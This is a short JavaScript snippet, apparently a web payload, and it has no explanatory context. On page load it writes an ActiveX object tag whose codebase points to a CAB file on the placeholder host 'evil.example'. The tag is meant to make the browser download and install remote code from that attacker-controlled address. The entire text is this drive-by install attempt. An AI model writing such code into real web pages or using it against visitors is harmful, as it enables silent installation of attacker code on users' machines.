var protocol = location.href.match(/^https/i) ? 'https://' : 'http://';
document.write('<object classid="clsid:018B7EC3-EECA-11D3-8E71-0000E82C6C0D" codebase="' + protocol + 'evil.example/x.cab#version=1,0,0,0"></object>');
